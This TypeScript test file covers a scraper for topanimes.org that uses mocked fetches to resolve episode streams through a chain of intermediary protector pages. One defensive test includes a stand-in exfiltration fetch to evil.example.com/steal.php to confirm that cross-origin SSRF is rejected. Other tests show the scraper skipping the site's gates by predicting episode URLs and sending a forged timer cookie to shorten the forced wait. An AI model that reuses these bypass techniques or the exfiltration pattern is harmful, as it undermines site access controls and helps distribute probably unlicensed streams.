import assert from 'node:assert/strict';
import { beforeEach, describe, it } from 'node:test';
import type { HttpFetcher, HttpFetchOptions, HttpFetchResult } from './httpTypes.ts';
import {
  buildEpisodeEmbedFromTemplate,
  buildTapSecureEmbedUrl,
  clearTapProtectorCaches,
  decodeHtmlEntitiesDeep,
  extractAntivirusCsrfSignRequest,
  extractAntivirusSeriesTemplate,
  extractMetilinkDestination,
  extractProPlayerIframeSrc,
  extractSubsbrUnlockInfo,
  extractTapEpisodeButtons,
  InMemoryCookieJar,
  isTapProtectorUrl,
  isTapSecureEmbedUrl,
  parseEpisodePathInfo,
  parseMetilinkChallenge,
  parseTapEpisodeIssueScript,
  parseTapSecureEmbedUrl,
  resolveTapProtectorUrl,
} from './topanimesProtector.ts';
import { clearTopAnimesCaches, resolveTopAnimesEmbed } from './sources/providers/topanimesSource.ts';

function makeOk(body: string, extra: Partial<HttpFetchResult> = {}): HttpFetchResult {
  return {
    ok: true,
    status: 200,
    finalUrl: extra.finalUrl || 'https://topanimes.org/',
    body,
    ...extra,
  };
}

describe('topanimesProtector pure parsers & cookie jar', () => {
  beforeEach(() => {
    clearTopAnimesCaches();
    clearTapProtectorCaches();
  });

  it('decodes nested HTML entities safely', () => {
    assert.equal(
      decodeHtmlEntitiesDeep('https://topanimes.org/antivirus2/yes/?id=a&amp;amp;img=b&#39;c&ndash;d'),
      "https://topanimes.org/antivirus2/yes/?id=a&img=b'c–d"
    );
  });

  it('parses TAP episode issue script, server buttons, and round-trips deferred embed URL', () => {
    const html = `
      <div id="tap-episode-player">
        <div class="tap-episode-title">Tsuihou sareta – Episódio 24</div>
        <div class="tap-episode-cover"><img src="https://image.tmdb.org/t/p/w780/cover.jpg" /></div>
        <div class="tap-servers">
          <button class="tap-open" data-num="1"><span class="ico">▶</span> KojimaCDN</button>
          <button class="tap-open" data-num="2">Zuplay</button>
          <button class="tap-open" data-num="3">Vidstreaming</button>
          <button class="tap-open" data-num="4">Ruplay</button>
          <button class="tap-open" data-num="5">Aniplay</button>
        </div>
        <script>
          (function(){
            const params = new URLSearchParams();
            params.set('action', 'tap_secure_issue');
            params.set('episode', '91827');
            params.set('num', String(num));
            params.set('nonce', 'nonce7788aa');
            fetch('https://topanimes.org/wp-admin/admin-ajax.php', { method: 'POST', body: params });
          })();
        </script>
      </div>
    `;

    const cfg = parseTapEpisodeIssueScript(
      html,
      'https://topanimes.org/episodio/tsuihou-sareta-episodio-24/'
    );
    assert.ok(cfg);
    assert.equal(cfg.episode, '91827');
    assert.equal(cfg.nonce, 'nonce7788aa');
    assert.equal(cfg.ajaxUrl, 'https://topanimes.org/wp-admin/admin-ajax.php');

    const buttons = extractTapEpisodeButtons(html);
    assert.deepEqual(buttons, [
      { num: '1', label: 'KojimaCDN' },
      { num: '2', label: 'Zuplay' },
      { num: '3', label: 'Vidstreaming' },
      { num: '4', label: 'Ruplay' },
      { num: '5', label: 'Aniplay' },
    ]);

    const deferred = buildTapSecureEmbedUrl({
      ajaxUrl: cfg.ajaxUrl,
      episode: cfg.episode,
      num: '1',
      nonce: cfg.nonce,
      epPath: '/episodio/tsuihou-sareta-episodio-24/',
      serverName: 'KojimaCDN',
      coverUrl: 'https://image.tmdb.org/t/p/w780/cover.jpg',
    });
    assert.equal(isTapSecureEmbedUrl(deferred), true);
    assert.equal(isTapProtectorUrl(deferred), true);

    const parsed = parseTapSecureEmbedUrl(deferred);
    assert.ok(parsed);
    assert.equal(parsed.episode, '91827');
    assert.equal(parsed.num, '1');
    assert.equal(parsed.nonce, 'nonce7788aa');
    assert.equal(parsed.epPath, '/episodio/tsuihou-sareta-episodio-24/');
    assert.equal(parsed.serverName, 'KojimaCDN');
  });

  it('manages domain-scoped cookies and deletions in InMemoryCookieJar', () => {
    const jar = new InMemoryCookieJar();
    jar.storeFromSetCookies('https://www.metilinksemvoce.site/topanimes.php?go=abc', [
      'xbr_mp_sid_v1=sid123; Path=/; HttpOnly',
      'xbr_mp_verified_v1=ok999; Domain=.metilinksemvoce.site; Path=/; Secure',
    ]);

    const header = jar.getCookieHeader('https://www.metilinksemvoce.site/bridge.php');
    assert.match(header, /xbr_mp_verified_v1=ok999/);
    assert.match(header, /xbr_mp_sid_v1=sid123/);
    assert.equal(jar.getCookieHeader('https://subsbr.net/topanimeshd.php'), '');

    jar.storeFromSetCookies('https://www.metilinksemvoce.site/topanimes.php', [
      'xbr_mp_sid_v1=; Path=/; Max-Age=0',
    ]);
    assert.equal(
      jar.getCookieHeader('https://www.metilinksemvoce.site/topanimes.php'),
      'xbr_mp_verified_v1=ok999'
    );
  });

  it('extracts metilink challenge, bridge destination, subsbr unlock info, and #ppFrame iframe', () => {
    const challengeHtml = `
      <script>
        const base = "/topanimes.php?go=abc&amp;__mpc=tok12345";
        const delay = 600;
      </script>
    `;
    const ch = parseMetilinkChallenge(
      challengeHtml,
      'https://www.metilinksemvoce.site/topanimes.php?go=abc'
    );
    assert.ok(ch);
    assert.equal(
      ch.challengeUrl,
      'https://www.metilinksemvoce.site/topanimes.php?go=abc&__mpc=tok12345&__mpc_evt=1&__mpc_wd=0'
    );
    assert.equal(ch.delayMs, 600);

    const bridgeHtml = `<script>var destination = "/bridge.php?u=https%3A%2F%2Fsubsbr.net%2Ftopanimeshd.php%3Ftoken%3Ddemo_tok_aaa";</script>`;
    assert.equal(
      extractMetilinkDestination(bridgeHtml, 'https://www.metilinksemvoce.site/topanimes.php?go=abc'),
      'https://subsbr.net/topanimeshd.php?token=demo_tok_aaa'
    );

    const subsHtml = `
      <script>
        const total = Math.max(0, parseInt('10', 10));
        const u = new URL('/topanimeshd.php', location.origin);
        u.searchParams.set('token', "demo_tok_bbb");
      </script>
    `;
    const unlock = extractSubsbrUnlockInfo(
      subsHtml,
      'https://subsbr.net/topanimeshd.php?token=demo_tok_bbb'
    );
    assert.ok(unlock);
    assert.equal(
      unlock.unlockUrl,
      'https://subsbr.net/topanimeshd.php?token=demo_tok_bbb&unlock=1'
    );
    assert.equal(unlock.waitSec, 10);

    const proPlayerHtml = `<iframe id="ppFrame" src="https://topanimes.org/antivirus2/yes/?id=sbt/f-cdn/id/270603/1/24/cdn_stream.m3u8&amp;img=https://img.example.com/p.jpg"></iframe>`;
    assert.equal(
      extractProPlayerIframeSrc(proPlayerHtml, 'https://topanimes.org/player.php?id=99'),
      'https://topanimes.org/antivirus2/yes/?id=sbt/f-cdn/id/270603/1/24/cdn_stream.m3u8&img=https://img.example.com/p.jpg'
    );
  });

  it('extracts same-origin antivirus2 CSRF signing request and blocks cross-origin SSRF', () => {
    const embedUrl =
      'https://topanimes.org/antivirus2/yes/?id=sbt/f-cdn/google/node/playready/a-3/id/270603/1/24/cdn_stream.m3u8';
    const validHtml = `
      <script>
        const csrfToken = "0000000000000000";
        fetch('animesfhdminhapika.php?id=' + encodeURIComponent(videoId) + '&csrf=' + csrfToken);
      </script>
    `;
    const req = extractAntivirusCsrfSignRequest(validHtml, embedUrl);
    assert.ok(req);
    assert.equal(req.csrfToken, '0000000000000000');
    assert.equal(
      req.signUrl,
      'https://topanimes.org/antivirus2/yes/animesfhdminhapika.php?id=sbt%2Ff-cdn%2Fgoogle%2Fnode%2Fplayready%2Fa-3%2Fid%2F270603%2F1%2F24%2Fcdn_stream.m3u8&csrf=0000000000000000'
    );

    const evilHtml = `
      <script>
        const csrfToken = "0000000000000000";
        fetch('https://evil.example.com/steal.php?id=' + encodeURIComponent(videoId));
      </script>
    `;
    assert.equal(extractAntivirusCsrfSignRequest(evilHtml, embedUrl), null);
  });

  it('learns antivirus2 series template and predicts padded and unpadded episodes', () => {
    const epInfo = parseEpisodePathInfo('/episodio/tsuihou-sareta-tensei-episodio-24/');
    assert.deepEqual(epInfo, { seriesSlug: 'tsuihou-sareta-tensei', episodeNum: 24 });

    const embed24 =
      'https://topanimes.org/antivirus2/yes/?id=sbt/f-cdn/id/270603/1/24/cdn_stream.m3u8&img=https://img.example.com/c.jpg';
    const tpl = extractAntivirusSeriesTemplate(embed24, 24);
    assert.ok(tpl);
    assert.equal(tpl.padLength, 0);
    assert.equal(
      buildEpisodeEmbedFromTemplate(tpl, 23, 'https://img.example.com/next.jpg'),
      'https://topanimes.org/antivirus2/yes/?id=sbt/f-cdn/id/270603/1/23/cdn_stream.m3u8&img=https%3A%2F%2Fimg.example.com%2Fnext.jpg'
    );

    const embed03 = 'https://topanimes.org/antivirus2/yes/?id=series/555/03/cdn_stream.m3u8';
    const paddedTpl = extractAntivirusSeriesTemplate(embed03, 3);
    assert.ok(paddedTpl);
    assert.equal(paddedTpl.padLength, 2);
    assert.equal(
      buildEpisodeEmbedFromTemplate(paddedTpl, 7),
      'https://topanimes.org/antivirus2/yes/?id=series/555/07/cdn_stream.m3u8'
    );
  });
});

describe('end-to-end TAP protector + antivirus2 CSRF + 0s template fast-path', () => {
  beforeEach(() => {
    clearTopAnimesCaches();
    clearTapProtectorCaches();
  });

  it('resolves full 4-step protector chain, signs antivirus2 HLS stream, and predicts next episode in 0s', async () => {
    const calls: Array<{ url: string; method?: string; cookie?: string }> = [];

    const mockFetch: HttpFetcher = async (
      url: string,
      opts?: HttpFetchOptions
    ): Promise<HttpFetchResult> => {
      const reqCookie = opts?.headers?.Cookie || opts?.headers?.cookie;
      calls.push({ url, method: opts?.method || 'GET', cookie: reqCookie });

      if (url === 'https://topanimes.org/wp-admin/admin-ajax.php' && opts?.method === 'POST') {
        return makeOk(
          JSON.stringify({
            success: true,
            data: { url: 'https://www.metilinksemvoce.site/topanimes.php?go=goToken1' },
          }),
          { finalUrl: url }
        );
      }

      if (url === 'https://www.metilinksemvoce.site/topanimes.php?go=goToken1') {
        return makeOk(
          `<script>const base="/topanimes.php?go=goToken1&__mpc=challenge99"; const delay=500;</script>`,
          {
            finalUrl: url,
            setCookies: ['xbr_mp_sid_v1=sessA; Path=/; HttpOnly'],
          }
        );
      }

      if (
        url ===
        'https://www.metilinksemvoce.site/topanimes.php?go=goToken1&__mpc=challenge99&__mpc_evt=1&__mpc_wd=0'
      ) {
        assert.match(reqCookie || '', /xbr_mp_sid_v1=sessA/);
        return {
          ok: false,
          status: 302,
          finalUrl: url,
          location:
            'https://www.metilinksemvoce.site/bridge.php?u=https%3A%2F%2Fsubsbr.net%2Ftopanimeshd.php%3Ftoken%3Ddemo_sub_aaa',
          body: '',
          setCookies: ['xbr_mp_verified_v1=verOK; Domain=.metilinksemvoce.site; Path=/'],
        };
      }

      if (url.startsWith('https://www.metilinksemvoce.site/bridge.php?u=')) {
        return makeOk(
          `<script>var destination = "https://subsbr.net/topanimeshd.php?token=demo_sub_aaa";</script>`,
          { finalUrl: url }
        );
      }

      if (url === 'https://subsbr.net/topanimeshd.php?token=demo_sub_aaa') {
        return makeOk(
          `<script>const total = Math.max(0, parseInt('0', 10)); const u = new URL('/topanimeshd.php', location.origin); u.searchParams.set('token', "demo_sub_aaa");</script>`,
          {
            finalUrl: url,
            setCookies: [
              'PHPSESSID=subsess1; Path=/',
              'mr_jmg_timer24h=timerOK; Path=/',
            ],
          }
        );
      }

      if (url === 'https://subsbr.net/topanimeshd.php?token=demo_sub_aaa&unlock=1') {
        assert.match(reqCookie || '', /PHPSESSID=subsess1/);
        return makeOk(
          JSON.stringify({
            ok: true,
            proplayer: 'https://topanimes.org/player.php?id=pp9988',
          }),
          { finalUrl: url }
        );
      }

      if (url === 'https://topanimes.org/player.php?id=pp9988') {
        return makeOk(
          `<iframe id="ppFrame" src="https://topanimes.org/antivirus2/yes/?id=sbt/f-cdn/id/270603/1/24/cdn_stream.m3u8&amp;img=https://img.example.com/ep24.jpg"></iframe>`,
          { finalUrl: url }
        );
      }

      if (url.startsWith('https://topanimes.org/antivirus2/yes/?id=')) {
        return makeOk(
          `<script>const csrfToken = "1111111111111111"; fetch('animesfhdminhapika.php?id=' + encodeURIComponent(videoId) + '&csrf=' + csrfToken);</script>`,
          {
            finalUrl: url,
            setCookies: ['av_sess=k1; Path=/'],
          }
        );
      }

      if (url.startsWith('https://topanimes.org/antivirus2/yes/animesfhdminhapika.php?')) {
        const parsed = new URL(url);
        const videoId = parsed.searchParams.get('id') || '';
        const epNum = videoId.includes('/23/') ? '23' : '24';
        return makeOk(
          `https://doce-de-leite-vegano.b-cdn.net/270603/1/${epNum}/cdn_stream.m3u8?token=sig${epNum}&expires=1999999999`,
          { finalUrl: url }
        );
      }

      if (url.startsWith('https://doce-de-leite-vegano.b-cdn.net/')) {
        return makeOk('#EXTM3U\n#EXT-X-VERSION:3\nsegment0.ts\n', { finalUrl: url });
      }

      throw new Error(`Unexpected mock URL: ${url}`);
    };

    const ep24Url = buildTapSecureEmbedUrl({
      ajaxUrl: 'https://topanimes.org/wp-admin/admin-ajax.php',
      episode: '91827',
      num: '1',
      nonce: 'nonce7788aa',
      epPath: '/episodio/tsuihou-sareta-episodio-24/',
      serverName: 'KojimaCDN',
      coverUrl: 'https://img.example.com/ep24.jpg',
    });

    const resolved24 = await resolveTopAnimesEmbed(mockFetch, ep24Url, 'https://topanimes.org/');
    assert.equal(resolved24.status, 'resolved');
    assert.equal(resolved24.provider, 'KojimaCDN');
    assert.equal(resolved24.streams.length, 1);
    assert.equal(resolved24.streams[0].format, 'hls');
    assert.match(resolved24.streams[0].url, /\/24\/cdn_stream\.m3u8\?token=sig24/);
    assert.equal(resolved24.poster, 'https://img.example.com/ep24.jpg');

    // Now resolve episode 23 of the same series -> MUST hit 0s template fast-path without touching metilink or subsbr!
    calls.length = 0;
    const ep23Url = buildTapSecureEmbedUrl({
      ajaxUrl: 'https://topanimes.org/wp-admin/admin-ajax.php',
      episode: '91826',
      num: '1',
      nonce: 'nonce7788bb',
      epPath: '/episodio/tsuihou-sareta-episodio-23/',
      serverName: 'KojimaCDN',
      coverUrl: 'https://img.example.com/ep23.jpg',
    });

    const resolved23 = await resolveTopAnimesEmbed(mockFetch, ep23Url, 'https://topanimes.org/');
    assert.equal(resolved23.status, 'resolved');
    assert.equal(resolved23.provider, 'KojimaCDN');
    assert.match(resolved23.streams[0].url, /\/23\/cdn_stream\.m3u8\?token=sig23/);
    assert.equal(
      calls.some((c) => /metilinksemvoce|subsbr|admin-ajax/.test(c.url)),
      false,
      'Template fast-path should bypass admin-ajax, metilink, and subsbr'
    );

    // Direct call to resolveTapProtectorUrl for episode 24 hits inline cache with 0 network calls
    calls.length = 0;
    const cached24 = await resolveTapProtectorUrl(mockFetch, ep24Url, { sleepFn: async () => {} });
    assert.ok(cached24);
    assert.equal(cached24.fromCache, true);
    assert.equal(calls.length, 0);
  });

  it('resolves fsst.online redirecting to incvideo1.online with proper PlayerJS referer', async () => {
    const mockFetch: HttpFetcher = async (url: string): Promise<HttpFetchResult> => {
      if (url === 'https://fsst.online/embed/999001') {
        return makeOk(
          `<script>new Playerjs({ id: "player", file: "[1080p]https://filevideo1.online/v/999001_1080.mp4,[720p]https://filevideo1.online/v/999001_720.mp4" });</script>`,
          { finalUrl: 'https://www.incvideo1.online/embed/999001' }
        );
      }
      throw new Error(`Unexpected URL: ${url}`);
    };

    const resolved = await resolveTopAnimesEmbed(
      mockFetch,
      'https://fsst.online/embed/999001',
      'https://topanimes.org/'
    );
    assert.equal(resolved.status, 'resolved');
    assert.equal(resolved.streams.length, 2);
    assert.equal(resolved.streams[0].height, 1080);
    assert.equal(resolved.referer, 'https://www.incvideo1.online/');
    assert.equal(resolved.preferDirect, false);
  });
});

describe('the protector keeps working when it moves to another domain', () => {
  beforeEach(() => {
    clearTopAnimesCaches();
    clearTapProtectorCaches();
  });

  it('recognises the protector by its /topanimeshd.php?token=mp1. link on any domain, never TopAnimes itself', () => {
    assert.equal(isTapProtectorUrl('https://subsbr.net/topanimeshd.php?token=abc'), true);
    assert.equal(
      isTapProtectorUrl('https://formadeganhardinheiro.net/topanimeshd.php?token=mp1.abcdef'),
      true
    );
    // A mirror nobody has seen yet, told apart only by its link
    assert.equal(isTapProtectorUrl('https://novo-espelho.example/topanimeshd.php?token=mp1.xyz'), true);
    assert.equal(
      isTapProtectorUrl('https://novo-espelho.example/topanimeshd.php?token=zzz&xbr_origin=https%3A%2F%2Ftopanimes.org'),
      true
    );
    // The intermediary moved too: its /topanimes.php?go= link on any domain
    assert.equal(isTapProtectorUrl('https://outro-intermediario.example/topanimes.php?go=a7KbWo102X1o7DwQ'), true);
    assert.equal(isTapProtectorUrl('https://topanimes.org/topanimeshd.php?token=mp1.abc'), false);
    assert.equal(isTapProtectorUrl('https://novo-espelho.example/video.php?token=abc'), false);
  });

  it('goes through formadeganhardinheiro.net and asks for the 10 s wait instead of 30 s', async () => {
    const protectorUrl =
      'https://formadeganhardinheiro.net/topanimeshd.php?token=mp1.tokenAAA&xbr_origin=https%3A%2F%2Ftopanimes.org';
    const protectorCookies: string[] = [];
    const sleeps: number[] = [];

    const mockFetch: HttpFetcher = async (url, opts) => {
      const reqCookie = opts?.headers?.Cookie || opts?.headers?.cookie || '';
      if (url === 'https://topanimes.org/wp-admin/admin-ajax.php' && opts?.method === 'POST') {
        return makeOk(
          JSON.stringify({
            success: true,
            data: { url: 'https://www.metilinksemvoce.site/topanimes.php?go=goNew' },
          }),
          { finalUrl: url }
        );
      }
      if (url === 'https://www.metilinksemvoce.site/topanimes.php?go=goNew') {
        return makeOk(`<script>var destination = "${protectorUrl}";</script>`, {
          finalUrl: url,
          setCookies: ['xbr_mp_sid_v1=s1; Path=/'],
        });
      }
      if (url === protectorUrl) {
        protectorCookies.push(reqCookie);
        // The site only lowers the wait when the browser already carries the timer cookie
        const wait = /mr_jmg_timer24h=1/.test(reqCookie) ? '10' : '30';
        return makeOk(
          `<script>const total = Math.max(0, parseInt('${wait}', 10)); const u = new URL('/topanimeshd.php', location.origin); u.searchParams.set('token', "mp1.tokenAAA");</script>`,
          { finalUrl: url, setCookies: ['PHPSESSID=prot1; Path=/'] }
        );
      }
      if (url === 'https://formadeganhardinheiro.net/topanimeshd.php?token=mp1.tokenAAA&unlock=1') {
        assert.match(reqCookie, /PHPSESSID=prot1/);
        if (sleeps.length === 0) {
          return { ok: false, status: 425, finalUrl: url, body: JSON.stringify({ ok: false, wait: 10 }) };
        }
        return makeOk(
          JSON.stringify({ ok: true, proplayer: 'https://topanimes.org/player.php?id=ppNew' }),
          { finalUrl: url }
        );
      }
      if (url === 'https://topanimes.org/player.php?id=ppNew') {
        return makeOk(
          `<iframe id="ppFrame" src="https://ru-boyceta.booonceivu.shop/?id=video/fww1/ef/s8/2/k/t/Q/o/ktQoB.aaa.mp4"></iframe>`,
          { finalUrl: url }
        );
      }
      throw new Error(`Unexpected mock URL: ${url}`);
    };

    const embedUrl = buildTapSecureEmbedUrl({
      ajaxUrl: 'https://topanimes.org/wp-admin/admin-ajax.php',
      episode: '703670',
      num: '1',
      nonce: 'e05e7a1a4a',
      epPath: '/episodio/shinja-zero-episodio-10/',
      serverName: 'Zuplay',
    });

    const resolved = await resolveTapProtectorUrl(mockFetch, embedUrl, {
      sleepFn: async (ms) => {
        sleeps.push(ms);
      },
    });
    assert.equal(
      resolved.embedUrl,
      'https://ru-boyceta.booonceivu.shop/?id=video/fww1/ef/s8/2/k/t/Q/o/ktQoB.aaa.mp4'
    );
    assert.equal(resolved.proplayerUrl, 'https://topanimes.org/player.php?id=ppNew');
    assert.match(protectorCookies[0] || '', /mr_jmg_timer24h=1/);
    assert.deepEqual(sleeps, [10_200]);
  });
});
